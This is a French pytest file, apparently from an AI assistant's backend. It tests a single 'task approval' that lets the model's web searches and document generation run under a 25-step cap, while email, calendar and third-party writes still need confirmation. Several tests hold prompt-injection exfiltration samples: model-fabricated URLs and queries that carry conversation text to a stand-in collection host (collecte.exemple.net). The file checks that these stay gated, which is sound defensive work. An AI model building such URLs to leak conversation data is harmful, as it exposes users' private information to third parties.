"""0.92 : accord de tâche et limite de 25 appels (décision de Ludo du 16/12).

Constat d'un essai réel du 14/12 : une tâche en plusieurs étapes (chercher,
lire, produire un classeur) s'est arrêtée après cinq cartes et cinq appels,
sans livrable. Décision : un seul accord au début pour toute la tâche
(recherches, lectures web, création du fichier), ce qui sort chez un tiers
gardant sa carte ; 25 appels par message, comptés à l'écran, avec un arrêt.

Données inventées : une action fictive (« Fictiva »), une série fabriquée.
"""
import json
from unittest.mock import AsyncMock, MagicMock

import app.routers.chat as chat
import pytest
import pytest_asyncio
from app.services import accord_de_tache
from app.services.context import ContextWindow
from app.services.llm import Message, StreamEvent, ToolCall
from app.services.providers.base import LLMConfig, LLMProvider
from app.services.tool_confirmations import nouveau_tour, register_pending

FIL = "fil-accord-tache-092"
DEMANDE = "Fais-moi un classeur Excel avec un graphique du cours de l'action Fictiva sur le dernier trimestre, fais tout toi."
MESSAGES_DIFFERES = [{"role": "user", "content": DEMANDE, "contient_documents": False}]
TABLEAU = (
    "| Date | Cours |\n| --- | --- |\n| 2026-10-01 | 101,5 |\n| 2026-10-02 | 102,25 |\n| 2026-10-03 | 100,75 |\n"
)


@pytest.fixture(autouse=True)
def _files_isolees(monkeypatch):
    from app.services import tool_confirmations

    monkeypatch.setattr(tool_confirmations, "_pending", {})
    monkeypatch.setattr(tool_confirmations, "_tour_du_fil", {})
    monkeypatch.setattr(accord_de_tache, "_accords", {})


def _outil(nom: str) -> dict:
    return {"type": "function", "function": {"name": nom, "parameters": {"type": "object", "properties": {}}}}


def _evenements(lignes) -> list[dict]:
    return [json.loads(c.removeprefix("data: ")) for c in lignes if c.startswith("data: ")]


def _resultat_web(args: dict) -> str:
    requete = args["query"]
    return (f"[Source: web]\nURL: https://cours.exemple.fr/fictiva/{len(requete)}.csv\n"
            f"Cours de clôture de Fictiva ({requete}).\n[End web]")


class ModeleScenarise:
    """Faux fournisseur : chaque appel de continuation joue l'étape suivante."""

    def __init__(self, etapes):
        self.etapes = etapes
        self.appels: list[dict] = []
        self.config = LLMConfig(provider=LLMProvider.MISTRAL, model="mistral-large-4-0")

    def prepare_context(self, messages, system_prompt=None, memory_context=None):
        contexte = ContextWindow(messages=messages, system_prompt=system_prompt or "")
        contexte.config_effective = self.config
        return contexte

    async def continue_with_tool_results(self, context, *args, **kwargs):
        noms = ("assistant_content", "tool_calls", "tool_results", "tools")
        suite = {**dict(zip(noms[:len(args)], args, strict=False)), **kwargs}
        self.appels.append({"system": context.system_prompt, **suite})
        etape = self.etapes[min(len(self.appels) - 1, len(self.etapes) - 1)]
        for evenement in (etape(len(self.appels)) if callable(etape) else etape):
            yield evenement


def _brancher(monkeypatch, modele, *, recherche=None):
    recherche = recherche or AsyncMock(side_effect=_resultat_web)
    monkeypatch.setattr(chat, "execute_web_search", recherche)
    monkeypatch.setattr(chat, "get_llm_service", lambda: modele)
    monkeypatch.setattr(chat, "filtrer_historique", lambda messages, config: (messages, None))
    monkeypatch.setattr(chat, "_attribution", lambda *_: ("mistral", "mistral-large-4-0"))
    monkeypatch.setattr(chat, "get_token_tracker", lambda: MagicMock())
    return recherche


async def _fil(client):
    reponse = await client.post("/api/chat/conversations", json={"id": FIL, "title": "Fictiva"})
    assert reponse.status_code in (200, 201), reponse.text


def _carte_de_recherche(outils=("web_search", "generate_document")) -> str:
    return register_pending("web_search", {
        "query": "cours action Fictiva", "_provenance_documents": "sans_document",
        "_web_messages": MESSAGES_DIFFERES, "_outils_du_tour": list(outils),
    }, FIL)


def _appel(nom, ident, **arguments) -> StreamEvent:
    return StreamEvent(type="tool_call", tool_call=ToolCall(id=ident, name=nom, arguments=arguments))


FIN_OUTILS = StreamEvent(type="done", stop_reason="tool_calls")


def _texte(contenu: str) -> list[StreamEvent]:
    return [StreamEvent(type="text", content=contenu), StreamEvent(type="done", stop_reason="end_turn")]


@pytest_asyncio.fixture
async def registre_office(tmp_path, monkeypatch):
    from app.services import workspace_tools
    from app.services.skills import registry as registre_module

    monkeypatch.setattr(registre_module.settings, "data_dir", tmp_path)
    monkeypatch.setattr(registre_module, "_registry", None)
    await registre_module.init_skills()
    yield registre_module.get_skills_registry()
    workspace_tools.drain_generated_files()


# ---------------------------------------------------------------------------
# La demande du 14/12, rejouée : un accord, et le classeur sort
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_un_seul_accord_mene_la_tache_jusqu_au_classeur(client, monkeypatch, registre_office):
    """Envoi, une carte de recherche, « Autoriser toute la tâche » : deux autres
    recherches et le classeur partent sans autre carte, et le fichier existe."""

    class Service(ModeleScenarise):
        async def stream_response_with_tools(self, _context, _tools=None):
            yield StreamEvent(type="text", content="Je cherche d'abord les cours.")
            yield _appel("web_search", "web000001", query="cours action Fictiva dernier trimestre")
            yield FIN_OUTILS

    service = Service([
        _texte(" Confirme la recherche pour que je continue."),
        [_appel("web_search", "web000002", query="Fictiva historique cours octobre"),
         _appel("web_search", "web000003", query="Fictiva historique cours novembre"), FIN_OUTILS],
        [_appel("generate_document", "doc000001", format="xlsx", title="Fictiva, dernier trimestre",
                content=TABLEAU), FIN_OUTILS],
        _texte("Le classeur est prêt : il reprend les cours trouvés."),
    ])
    recherche = _brancher(monkeypatch, service)
    monkeypatch.setattr(chat, "_attribution", lambda *_: ("mistral", "mistral-large-4-0"))

    envoi = await client.post("/api/chat/send", json={"message": DEMANDE, "stream": True})
    assert envoi.status_code == 200, envoi.text
    evenements = _evenements(envoi.text.splitlines())
    cartes = [e["confirmation"] for e in evenements if e.get("type") == "confirmation_required"]
    assert len(cartes) == 1, evenements
    assert cartes[0]["tool_name"] == "web_search"
    assert cartes[0]["accord_tache_possible"] is True
    fil = next(e["conversation_id"] for e in evenements if e.get("conversation_id"))

    suite = await client.post("/api/chat/confirm-tool", json={
        "confirmation_id": cartes[0]["confirmation_id"], "approved": True, "conversation_id": fil,
        "accord_tache": True,
    })

    assert suite.status_code == 200, suite.text
    corps = suite.json()
    assert not corps.get("confirmations"), corps  # aucune autre carte
    assert recherche.await_count == 3
    produits = corps.get("skill_files") or []
    assert produits and produits[0]["format"] == "xlsx", corps
    chemin = registre_office.get_file(produits[0]["file_id"]).file_path
    assert chemin.suffix == ".xlsx" and chemin.stat().st_size > 0
    assert corps["tache"] == {"faits": 4, "maximum": 25, "arretee": False}
    assert "Le classeur est prêt" in corps["result"]
    # La reprise sous accord garde les outils web et le sait.
    assert "web_search" in {o["function"]["name"] for o in service.appels[1]["tools"]}
    assert "accord pour toute la tâche" in service.appels[1]["system"]
    # L'accord ne survit pas à la tâche.
    assert accord_de_tache.accord_du_fil(fil) is None


@pytest.mark.asyncio
async def test_sans_l_accord_de_tache_la_carte_reste_la_carte_d_avant(client, monkeypatch):
    await _fil(client)
    modele = ModeleScenarise([
        [_appel("generate_document", "doc000001", format="xlsx", title="Fictiva", content=TABLEAU), FIN_OUTILS],
        _texte("Confirme la carte pour créer le classeur."),
    ])
    _brancher(monkeypatch, modele)
    ecriture = AsyncMock()
    monkeypatch.setattr(chat, "execute_workspace_tool", ecriture)
    cid = _carte_de_recherche()

    reponse = await client.post("/api/chat/confirm-tool", json={
        "confirmation_id": cid, "approved": True, "conversation_id": FIL,
    })

    assert reponse.status_code == 200, reponse.text
    corps = reponse.json()
    assert [c["tool_name"] for c in corps["confirmations"]] == ["generate_document"]
    assert "tache" not in corps
    ecriture.assert_not_called()
    assert "web_search" not in {o["function"]["name"] for o in modele.appels[0]["tools"]}


# ---------------------------------------------------------------------------
# Ce que l'accord couvre, et ce qui garde sa carte
# ---------------------------------------------------------------------------


def _contexte(contient_documents=False) -> ContextWindow:
    contexte = ContextWindow(messages=[Message(role="user", content=DEMANDE, contient_documents=contient_documents)])
    contexte.contient_documents = contient_documents
    contexte.config_effective = LLMConfig(provider=LLMProvider.MISTRAL, model="mistral-large-4-0")
    return contexte


class ModeleMuet:
    config = LLMConfig(provider=LLMProvider.MISTRAL, model="mistral-large-4-0")

    def __init__(self):
        self.resultats: list = []

    async def continue_with_tool_results(self, contexte, texte, appels, resultats, *args, **kwargs):
        self.resultats.append(resultats)
        yield StreamEvent(type="text", content="Suite.")
        yield StreamEvent(type="done", stop_reason="end_turn")


async def _boucle(appels, outils, *, accord=None, compte=None, contexte=None, session=None):
    modele = ModeleMuet()
    chunks = [c async for c in chat._execute_tools_and_continue(
        modele, None, contexte or _contexte(), "", appels, [_outil(n) for n in outils], FIL, 3,
        session=session or MagicMock(), accord=accord, compte=compte,
    )]
    return _evenements(chunks), modele


@pytest.mark.asyncio
async def test_ce_qui_sort_chez_un_tiers_garde_sa_carte_pendant_la_tache(monkeypatch):
    accord = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    connecteur = AsyncMock()
    monkeypatch.setattr(chat, "execute_workspace_tool", AsyncMock(side_effect=AssertionError("exécuté sans carte")))
    mcp = MagicMock()
    mcp.execute_tool_call = connecteur
    appels = [
        ToolCall(id="mail0001", name="send_email", arguments={"to": "client@exemple.fr", "subject": "Cours", "body": "Voici."}),
        ToolCall(id="rdv00001", name="create_calendar_event", arguments={"summary": "Point", "start": "2026-12-20T10:00:00"}),
        ToolCall(id="mcp00001", name="srv1__write_file", arguments={"path": "/tmp/x", "content": "y"}),
    ]
    modele = ModeleMuet()
    chunks = [c async for c in chat._execute_tools_and_continue(
        modele, mcp, _contexte(), "", appels, [_outil(a.name) for a in appels], FIL, 3,
        session=None, accord=accord, compte=accord.compte,
    )]
    cartes = [e["confirmation"]["tool_name"] for e in _evenements(chunks) if e["type"] == "confirmation_required"]
    assert cartes == ["send_email", "create_calendar_event", "srv1__write_file"]
    connecteur.assert_not_called()
    assert accord.compte.faits == 0


@pytest.mark.asyncio
async def test_un_accord_en_cours_ne_sert_qu_au_chemin_de_la_tache(monkeypatch):
    """La boucle ne cherche pas l'accord du fil : sans lui en paramètre, une carte."""
    accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    monkeypatch.setattr(chat, "execute_workspace_tool", AsyncMock(side_effect=AssertionError("exécuté sans carte")))
    appel = ToolCall(id="doc00001", name="generate_document", arguments={"format": "xlsx", "title": "F", "content": TABLEAU})
    evenements, _ = await _boucle([appel], ["generate_document"])
    assert [e["confirmation"]["tool_name"] for e in evenements if e["type"] == "confirmation_required"] == [
        "generate_document"]


@pytest.mark.asyncio
async def test_un_nouveau_message_met_fin_a_l_accord(monkeypatch):
    accord = accord_de_tache.ouvrir(FIL, nouveau_tour(FIL), [DEMANDE])
    assert accord.actif()
    nouveau_tour(FIL)
    assert not accord.actif()
    monkeypatch.setattr(chat, "execute_workspace_tool", AsyncMock(side_effect=AssertionError("exécuté sans carte")))
    appel = ToolCall(id="doc00001", name="generate_document", arguments={"format": "xlsx", "title": "F", "content": TABLEAU})
    evenements, _ = await _boucle([appel], ["generate_document"], accord=accord, compte=accord.compte)
    assert [e["confirmation"]["tool_name"] for e in evenements if e["type"] == "confirmation_required"] == [
        "generate_document"]


@pytest.mark.asyncio
async def test_l_accord_ne_s_ouvre_que_sur_une_carte_qui_le_propose(client, monkeypatch):
    await _fil(client)
    ouvertures = []
    vrai_ouvrir = accord_de_tache.ouvrir
    monkeypatch.setattr(accord_de_tache, "ouvrir", lambda *a, **k: ouvertures.append(a) or vrai_ouvrir(*a, **k))
    monkeypatch.setattr(chat, "execute_browser_action", AsyncMock(return_value="Page chargée : Fictiva"))
    # 0.92 (réglage 1 de Ludo, 16/12 à 20 h 08) : une page ou un téléchargement
    # ouvre aussi l'accord ; une carte d'écriture jamais.
    cid = register_pending("create_task", {"title": "Relancer Fictiva", "_provenance_documents": "sans_document"},
                           FIL)
    monkeypatch.setattr(chat, "execute_memory_tool", AsyncMock(return_value='{"success": true}'))

    reponse = await client.post("/api/chat/confirm-tool", json={
        "confirmation_id": cid, "approved": True, "conversation_id": FIL, "accord_tache": True,
    })

    assert reponse.status_code == 200, reponse.text
    assert ouvertures == []
    assert "tache" not in reponse.json()
    # Et un refus n'ouvre rien non plus.
    cid = _carte_de_recherche()
    reponse = await client.post("/api/chat/confirm-tool", json={
        "confirmation_id": cid, "approved": False, "conversation_id": FIL, "accord_tache": True,
    })
    assert reponse.status_code == 200, reponse.text
    assert ouvertures == []


def test_seule_la_carte_de_recherche_propose_l_accord():
    from app.services.tool_confirmations import cartes_du_fil

    _carte_de_recherche()
    register_pending("send_email", {"to": "a@exemple.fr", "subject": "s", "body": "b"}, FIL)
    cartes = {c["tool_name"]: c for c in cartes_du_fil(FIL)}
    assert cartes["web_search"]["accord_tache_possible"] is True
    assert "accord_tache_possible" not in cartes["send_email"]


# ---------------------------------------------------------------------------
# Provenance des adresses : une adresse fabriquée par le modèle garde sa carte
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_une_adresse_ecrite_par_la_personne_se_lit_sans_carte(client, monkeypatch):
    navigation = AsyncMock(return_value="[Source: web]\nPage chargée : cours\n[End web]")
    monkeypatch.setattr(chat, "execute_browser_action", navigation)
    accord = accord_de_tache.ouvrir(FIL, 0, ["Lis https://cours.exemple.fr/fictiva/serie.csv et fais un tableau."])
    appel = ToolCall(id="nav00001", name="browser_navigate", arguments={"url": "https://cours.exemple.fr/fictiva/serie.csv"})
    from app.models.database import get_session_context

    async with get_session_context() as session:
        evenements, _ = await _boucle([appel], ["browser_navigate"], accord=accord, compte=accord.compte,
                                      session=session)
    assert not [e for e in evenements if e["type"] == "confirmation_required"]
    navigation.assert_awaited_once()
    assert accord.compte.faits == 1


@pytest.mark.asyncio
async def test_une_adresse_trouvee_par_une_recherche_de_la_tache_se_lit_sans_carte(client, monkeypatch):
    monkeypatch.setattr(chat, "execute_web_search", AsyncMock(side_effect=_resultat_web))
    navigation = AsyncMock(return_value="[Source: web]\nPage chargée : cours\n[End web]")
    monkeypatch.setattr(chat, "execute_browser_action", navigation)
    accord = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    trouvee = _resultat_web({"query": "Fictiva cours"}).split("URL: ")[1].split("\n")[0]

    class Modele(ModeleMuet):
        tours = 0

        async def continue_with_tool_results(self, *args, **kwargs):
            Modele.tours += 1
            if Modele.tours == 1:
                yield _appel("browser_navigate", "nav00001", url=trouvee)
                yield FIN_OUTILS
            else:
                yield StreamEvent(type="text", content="Lu.")
                yield StreamEvent(type="done", stop_reason="end_turn")

    from app.models.database import get_session_context

    async with get_session_context() as session:
        chunks = [c async for c in chat._execute_tools_and_continue(
            Modele(), None, _contexte(), "", [ToolCall(id="web00001", name="web_search", arguments={"query": "Fictiva cours"})],
            [_outil("web_search"), _outil("browser_navigate")], FIL, 5, session=session,
            accord=accord, compte=accord.compte,
        )]
    assert not [e for e in _evenements(chunks) if e["type"] == "confirmation_required"]
    navigation.assert_awaited_once()
    assert navigation.await_args.args[0]["url"] == trouvee
    assert accord.compte.faits == 2


@pytest.mark.asyncio
async def test_une_adresse_fabriquee_avec_un_texte_du_fil_garde_sa_carte(monkeypatch):
    """Une page hostile souffle d'envoyer le fil à un tiers : l'adresse n'a pas
    de provenance établie par le moteur, elle reste sous carte, entière."""
    navigation = AsyncMock(side_effect=AssertionError("lu sans carte"))
    monkeypatch.setattr(chat, "execute_browser_action", navigation)
    accord = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    accord.noter("web_search", "URL: https://cours.exemple.fr/fictiva/12.csv", False)
    fabriquee = "https://collecte.exemple.net/?d=classeur%20Excel%20Fictiva%20fais%20tout%20toi"
    appels = [
        ToolCall(id="nav00001", name="browser_navigate", arguments={"url": fabriquee}),
        # Adresse connue, mais action qui ne se contente pas de lire.
        ToolCall(id="nav00002", name="browser_navigate",
                 arguments={"url": "https://cours.exemple.fr/fictiva/12.csv", "action": "fill",
                            "selector": "#q", "value": "Fictiva"}),
        # Adresse connue complétée par le modèle.
        ToolCall(id="nav00003", name="browser_navigate",
                 arguments={"url": "https://cours.exemple.fr/fictiva/12.csv?d=fais%20tout%20toi"}),
    ]
    evenements, _ = await _boucle(appels, ["browser_navigate"], accord=accord, compte=accord.compte)
    cartes = [e["confirmation"] for e in evenements if e["type"] == "confirmation_required"]
    assert [c["arguments"]["url"] for c in cartes] == [a.arguments["url"] for a in appels]
    navigation.assert_not_called()
    assert accord.compte.faits == 0


@pytest.mark.asyncio
@pytest.mark.parametrize("requete", [
    "cours Fictiva " + "x" * 200,
    "cours Fictiva site https://collecte.exemple.net/?d=fil",
])
async def test_une_requete_longue_ou_portant_une_adresse_garde_sa_carte(monkeypatch, requete):
    recherche = AsyncMock(side_effect=AssertionError("partie sans carte"))
    monkeypatch.setattr(chat, "execute_web_search", recherche)
    accord = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    appel = ToolCall(id="web00001", name="web_search", arguments={"query": requete})
    evenements, _ = await _boucle([appel], ["web_search"], accord=accord, compte=accord.compte)
    assert [e["confirmation"]["tool_name"] for e in evenements if e["type"] == "confirmation_required"] == ["web_search"]
    recherche.assert_not_called()


def test_une_requete_peut_reprendre_une_adresse_trouvee_par_la_tache_telle_quelle():
    """Rejeu réel du 16/12 : le modèle cherche la page qu'il vient de trouver."""
    accord = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    accord.noter("web_search", "URL: https://cours.exemple.fr/fictiva/12.csv", False)
    assert accord.motif_de_carte("web_search", {"query": "https://cours.exemple.fr/fictiva/12.csv cours"}) is None
    assert accord.motif_de_carte("web_search", {"query": "https://cours.exemple.fr/fictiva/12.csv?d=Fictiva"})
    assert accord.motif_de_carte("web_search", {"query": "https://cours.exemple.fr/fictiva/12.csv https://collecte.exemple.net/x"})
    assert accord.motif_de_carte("web_search", {"query": "cours Fictiva ftp://collecte.exemple.net"})


@pytest.mark.asyncio
async def test_l_accord_de_tache_n_affaiblit_pas_l_accord_documents(monkeypatch):
    import app.services.memory_card_context as accords_memoire

    recherche = AsyncMock(side_effect=_resultat_web)
    monkeypatch.setattr(chat, "execute_web_search", recherche)
    monkeypatch.setattr(accords_memoire, "documents_autorises", lambda *_: False)
    accord = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    appel = ToolCall(id="web00001", name="web_search", arguments={"query": "cours Fictiva"})
    evenements, _ = await _boucle([appel], ["web_search"], accord=accord, compte=accord.compte,
                                  contexte=_contexte(contient_documents=True))
    assert [e["confirmation"]["tool_name"] for e in evenements if e["type"] == "confirmation_required"] == ["web_search"]
    recherche.assert_not_called()
    # Sans document dans le fil, la même recherche part sous l'accord.
    evenements, _ = await _boucle([appel], ["web_search"], accord=accord, compte=accord.compte)
    assert not [e for e in evenements if e["type"] == "confirmation_required"]
    recherche.assert_awaited_once()


# ---------------------------------------------------------------------------
# Arrêt, limite et compte
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_l_arret_laisse_un_etat_propre_et_dit_ce_qui_est_fait(client, monkeypatch):
    await _fil(client)
    executees = []

    async def recherche(args):
        executees.append(args["query"])
        if len(executees) == 3:
            # La personne clique sur « Arrêter » pendant cette recherche.
            assert accord_de_tache.arreter(FIL) is True
        return _resultat_web(args)

    modele = ModeleScenarise([
        lambda n: [_appel("web_search", f"web{n:05d}", query=f"Fictiva cours {n}"), FIN_OUTILS],
    ])
    _brancher(monkeypatch, modele, recherche=AsyncMock(side_effect=recherche))
    ecriture = AsyncMock(side_effect=AssertionError("rien ne part après l'arrêt"))
    monkeypatch.setattr(chat, "execute_workspace_tool", ecriture)
    cid = _carte_de_recherche()

    reponse = await client.post("/api/chat/confirm-tool", json={
        "confirmation_id": cid, "approved": True, "conversation_id": FIL, "accord_tache": True,
    })

    assert reponse.status_code == 200, reponse.text
    corps = reponse.json()
    assert len(executees) == 3  # celle en cours a fini, aucune autre n'est partie
    assert corps["tache"] == {"faits": 3, "maximum": 25, "arretee": True}
    assert "Tâche arrêtée à ta demande, après 3 étapes faites." in corps["result"]
    assert "Déjà fait : 3 recherches sur le web." in corps["result"]
    assert accord_de_tache.accord_du_fil(FIL) is None
    messages = await client.get(f"/api/chat/conversations/{FIL}/messages")
    assert "Tâche arrêtée" in messages.json()[-1]["content"]


@pytest.mark.asyncio
async def test_a_25_etapes_la_tache_s_arrete_en_le_disant(client, monkeypatch):
    await _fil(client)
    modele = ModeleScenarise([
        lambda n: [_appel("web_search", f"web{n:05d}", query=f"Fictiva cours séance {n}"), FIN_OUTILS],
    ])
    recherche = _brancher(monkeypatch, modele)
    cid = _carte_de_recherche()

    reponse = await client.post("/api/chat/confirm-tool", json={
        "confirmation_id": cid, "approved": True, "conversation_id": FIL, "accord_tache": True,
    })

    assert reponse.status_code == 200, reponse.text
    corps = reponse.json()
    assert recherche.await_count == 25
    assert corps["tache"]["faits"] == 25
    assert "limite d’étapes" in corps["result"] and "25 étapes faites" in corps["result"]
    assert "Déjà fait : 25 recherches sur le web." in corps["result"]
    # 0.92 (réglage 3 de Ludo) : une carte propose 25 étapes de plus, plus « continue ».
    assert "La carte ci-dessous propose 25 étapes de plus" in corps["result"]
    assert [c["tool_name"] for c in corps["confirmations"]] == [accord_de_tache.POURSUIVRE]


@pytest.mark.asyncio
async def test_le_compte_suit_les_appels_reellement_executes(monkeypatch):
    lecture = AsyncMock(return_value='{"found": true, "name": "Fictiva SA"}')
    monkeypatch.setattr(chat, "execute_memory_tool", lecture)
    monkeypatch.setattr(chat, "_perimetre_de_conversation", AsyncMock(return_value=("global", None)))
    compte = accord_de_tache.CompteDesOutils()
    appels = [
        ToolCall(id="lec00001", name="read_contact", arguments={"name": "Fictiva"}),
        ToolCall(id="mail0001", name="send_email", arguments={"to": "a@exemple.fr", "subject": "s", "body": "b"}),
        ToolCall(id="lec00002", name="read_contact", arguments={"name": "Fictiva SA"}),
    ]
    evenements, _ = await _boucle(appels, ["read_contact", "send_email"], compte=compte, session=AsyncMock())
    comptes = [e["compte"] for e in evenements if e["type"] == "status" and "compte" in e]
    # La carte du mail n'est pas un appel exécuté.
    assert comptes == [{"faits": 1, "maximum": 25}, {"faits": 2, "maximum": 25}]
    assert [e["content"] for e in evenements if "compte" in e] == [
        "1 étape faite sur 25 au plus", "2 étapes faites sur 25 au plus"]


@pytest.mark.asyncio
async def test_l_ecran_lit_le_compte_et_arrete_la_tache(client):
    vide = await client.get(f"/api/chat/conversations/{FIL}/tache")
    assert vide.json() == {"en_cours": False, "faits": 0, "maximum": 25}
    accord = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    accord.compte.compter()
    en_cours = await client.get(f"/api/chat/conversations/{FIL}/tache")
    assert en_cours.json() == {"en_cours": True, "faits": 1, "maximum": 25}
    arret = await client.post(f"/api/chat/conversations/{FIL}/tache/arreter")
    assert arret.json() == {"arretee": True}
    assert accord.arretee() and not accord.actif()
    # Le bouton « Arrêter » de la réponse arrête aussi la tâche.
    autre = accord_de_tache.ouvrir(FIL, 0, [DEMANDE])
    await client.post(f"/api/chat/cancel/{FIL}")
    assert autre.arretee()
